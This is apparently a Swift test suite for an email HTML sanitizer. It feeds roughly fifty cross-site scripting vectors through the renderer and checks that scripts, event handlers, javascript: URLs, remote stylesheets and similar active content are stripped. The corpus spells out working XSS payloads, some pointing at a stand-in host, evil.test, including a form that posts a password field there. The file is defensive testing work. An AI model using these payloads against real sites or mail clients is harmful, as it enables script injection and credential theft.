import Foundation
import Testing

@testable import TMMailContent

/// AC1: known XSS patterns are neutralized in the rendered document.
struct XSSCorpusTests {
    struct Vector: Sendable, CustomTestStringConvertible {
        let name: String
        let html: String
        var testDescription: String { name }
    }

    static let corpus: [Vector] = [
        Vector(name: "script tag", html: "<p>hi</p><script>alert(1)</script>"),
        Vector(name: "script split by nested tag", html: "<scr<script>ipt>alert(1)</scr</script>ipt>"),
        Vector(name: "uppercase script with attributes", html: "<SCRIPT SRC=//evil.test/x.js></SCRIPT>"),
        Vector(name: "img onerror", html: #"<img src="x" onerror="alert(1)">"#),
        Vector(name: "img onerror with slash separators", html: "<img/src=x/onerror=alert(1)>"),
        Vector(name: "img onerror unquoted remote", html: "<img src=https://evil.test/a.png onerror=alert(1)>"),
        Vector(name: "javascript href", html: #"<a href="javascript:alert(1)">click</a>"#),
        Vector(name: "javascript href mixed case and whitespace", html: "<a href=\"  JaVaScRiPt:alert(1)\">click</a>"),
        Vector(name: "javascript href with tab and newline", html: "<a href=\"java&#x09;scr&#x0A;ipt:alert(1)\">click</a>"),
        Vector(name: "entity obfuscated javascript href", html: #"<a href="&#106;&#97;&#118;&#97;&#115;&#99;&#114;&#105;&#112;&#116;&#58;alert(1)">click</a>"#),
        Vector(name: "named entity colon javascript href", html: #"<a href="javascript&colon;alert(1)">click</a>"#),
        Vector(name: "vbscript href", html: #"<a href="vbscript:msgbox(1)">click</a>"#),
        Vector(name: "javascript img src", html: #"<img src="javascript:alert(1)">"#),
        Vector(name: "data html href", html: #"<a href="data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==">x</a>"#),
        Vector(name: "data html img src", html: #"<img src="data:text/html,<script>alert(1)</script>">"#),
        Vector(name: "svg onload", html: #"<svg onload="alert(1)"><circle r="5"/></svg>"#),
        Vector(name: "svg script", html: #"<svg><script>alert(1)</script></svg>"#),
        Vector(name: "svg animate href", html: #"<svg><a><animate attributeName="href" values="javascript:alert(1)"/><text>x</text></a></svg>"#),
        Vector(name: "mathml mutation", html: "<math><mtext><table><mglyph><style><img src=x onerror=alert(1)>"),
        Vector(name: "noscript mutation", html: #"<noscript><p title="</noscript><img src=x onerror=alert(1)>">"#),
        Vector(name: "iframe srcdoc", html: #"<iframe srcdoc="<script>alert(1)</script>"></iframe>"#),
        Vector(name: "iframe javascript src", html: #"<iframe src="javascript:alert(1)"></iframe>"#),
        Vector(name: "object data", html: #"<object data="javascript:alert(1)"></object>"#),
        Vector(name: "embed src", html: #"<embed src="javascript:alert(1)">"#),
        Vector(name: "meta refresh", html: #"<meta http-equiv="refresh" content="0;url=javascript:alert(1)"><p>x</p>"#),
        Vector(name: "meta refresh in body", html: #"<p>x</p><meta http-equiv="refresh" content="0;url=https://evil.test">"#),
        Vector(name: "base href", html: #"<base href="javascript:alert(1)//"><a href="x">x</a>"#),
        Vector(name: "stylesheet link", html: #"<link rel="stylesheet" href="https://evil.test/x.css"><p>x</p>"#),
        Vector(name: "style block import", html: "<style>@import 'https://evil.test/x.css'; body{background:url(javascript:alert(1))}</style><p>x</p>"),
        Vector(name: "style expression", html: #"<div style="width: expression(alert(1))">x</div>"#),
        Vector(name: "style expression with comment", html: #"<div style="width: expr/**/ession(alert(1))">x</div>"#),
        Vector(name: "style url javascript", html: #"<div style="background: url(javascript:alert(1))">x</div>"#),
        Vector(name: "style css escape url", html: #"<div style="background: \75rl(https://evil.test/x.png)">x</div>"#),
        Vector(name: "style import", html: #"<div style="@import 'https://evil.test/x.css'">x</div>"#),
        Vector(name: "style fixed overlay", html: #"<div style="position:fixed;top:0;left:0;width:100%;height:100%">x</div>"#),
        Vector(name: "style behavior and binding", html: #"<div style="behavior:url(x.htc);-moz-binding:url(x.xml#y)">x</div>"#),
        Vector(name: "form action", html: #"<form action="javascript:alert(1)"><input type="submit" formaction="javascript:alert(1)"></form>"#),
        Vector(name: "form with remote action", html: #"<form action="https://evil.test/steal"><input name="pw"><button>Send</button></form>"#),
        Vector(name: "button formaction", html: #"<button formaction="javascript:alert(1)">x</button>"#),
        Vector(name: "body onload", html: #"<body onload="alert(1)"><p>x</p></body>"#),
        Vector(name: "details ontoggle", html: "<details open ontoggle=alert(1)><summary>x</summary></details>"),
        Vector(name: "video source onerror", html: "<video><source onerror=alert(1)></video>"),
        Vector(name: "textarea breakout", html: "<textarea></textarea><script>alert(1)</script>"),
        Vector(name: "comment breakout", html: "<!--><script>alert(1)</script>-->"),
        Vector(name: "conditional comment", html: "<!--[if gte mso 9]><script>alert(1)</script><![endif]-->"),
        Vector(name: "xml namespaced tag", html: #"<x:script xmlns:x="http://www.w3.org/1999/xhtml">alert(1)</x:script>"#),
        Vector(name: "null byte in tag", html: "<scr\u{0}ipt>alert(1)</scr\u{0}ipt>"),
        Vector(name: "event handler in link", html: #"<a href="https://example.test" onclick="alert(1)" onmouseover="alert(2)">x</a>"#),
        Vector(name: "target blank without noopener", html: #"<a href="https://example.test" target="_blank">x</a>"#),
    ]

    @Test(arguments: corpus)
    func neutralized(vector: Vector) {
        let rendered = MailRenderer.render(.html(vector.html))
        let output = rendered.html.lowercased()

        #expect(!output.contains("<script"), "\(vector.name): script tag survived")
        #expect(output.range(of: #"\bon\w+\s*="#, options: .regularExpression) == nil, "\(vector.name): event handler survived")
        #expect(!output.contains("javascript:"), "\(vector.name): javascript: survived")
        #expect(!output.contains("vbscript:"), "\(vector.name): vbscript: survived")
        #expect(!output.contains("data:text/html"), "\(vector.name): data:text/html survived")
        #expect(!output.contains("<iframe"))
        #expect(!output.contains("<object"))
        #expect(!output.contains("<embed"))
        #expect(!output.contains("<form"))
        #expect(!output.contains("<svg"))
        #expect(!output.contains("<math"))
        #expect(!output.contains("<base"))
        #expect(!output.contains("<link"))
        #expect(!output.contains("srcdoc"))
        #expect(!output.contains("formaction"))
        #expect(!output.contains("expression("))
        #expect(!output.contains("@import"))
        #expect(!output.contains("url("))
        #expect(!output.contains("position: fixed") && !output.contains("position:fixed"))
        #expect(!output.contains("target="))
        // The only meta tags are the ones this module writes.
        #expect(!bodyContent(rendered).lowercased().contains("<meta"))
        #expect(output.contains("http-equiv=\"content-security-policy\""))
        #expect(!output.contains("http-equiv=\"refresh\""))
    }

    @Test func sanitizingIsStable() {
        for vector in Self.corpus {
            let once = HTMLSanitizer.sanitize(vector.html)
            let twice = HTMLSanitizer.sanitize(once.html)
            #expect(once.html == twice.html, "\(vector.name): sanitizer output is not a fixed point")
        }
    }

    @Test func activeContentSetsBlockedFlag() {
        #expect(MailRenderer.render(.html("<script>alert(1)</script>")).hasBlockedContent)
        #expect(MailRenderer.render(.html(#"<a href="javascript:alert(1)">x</a>"#)).hasBlockedContent)
        #expect(MailRenderer.render(.html(#"<img src="x" onerror="alert(1)">"#)).hasBlockedContent)
        #expect(MailRenderer.render(.html(#"<div style="width:expression(1)">x</div>"#)).hasBlockedContent)
        #expect(MailRenderer.render(.html(#"<meta http-equiv="refresh" content="0;url=https://evil.test"><p>x</p>"#)).hasBlockedContent)
        #expect(!MailRenderer.render(.html("<style>p{color:red}</style><p>plain</p>")).hasBlockedContent)
    }

    @Test func benignFormattingSurvives() {
        let html = """
            <table width="600" cellpadding="0" border="0"><tr><td style="color: #333; font-size: 14px; padding: 4px" colspan="2">\
            <b>Hello</b> <i>there</i> <a href="https://example.test/path?a=1&b=2">link</a><br>\
            <ul><li>one</li><li>two</li></ul><blockquote>old</blockquote></td></tr></table>
            """
        let rendered = MailRenderer.render(.html(html))
        let body = bodyContent(rendered)
        #expect(body.contains("<table"))
        #expect(body.contains("<b>Hello</b>"))
        #expect(body.contains("<li>two</li>"))
        #expect(body.contains("font-size: 14px"))
        #expect(body.contains("colspan=\"2\""))
        #expect(body.contains(#"href="https://example.test/path?a=1&amp;b=2""#))
        #expect(body.contains(#"rel="noopener noreferrer""#))
        #expect(!rendered.hasBlockedContent)
    }

    @Test func allowedDataImagesAndDisallowedOnes() {
        let png = "data:image/png;base64,iVBORw0KGgo="
        let rendered = MailRenderer.render(.html(#"<img src="\#(png)"><img src="data:image/svg+xml;base64,PHN2Zz48L3N2Zz4="><img src="data:image/png;base64,AA\"onerror=alert(1)">"#))
        let body = bodyContent(rendered)
        #expect(body.contains(png))
        #expect(!body.contains("svg+xml"))
        #expect(!body.lowercased().contains("onerror"))
        #expect(rendered.hasBlockedContent)
    }

    @Test func deeplyNestedMarkupDoesNotCrash() {
        let depth = 5000
        let html = String(repeating: "<div>", count: depth) + "deep" + String(repeating: "</div>", count: depth)
        let rendered = MailRenderer.render(.html(html))
        #expect(rendered.hasBlockedContent)
    }
}
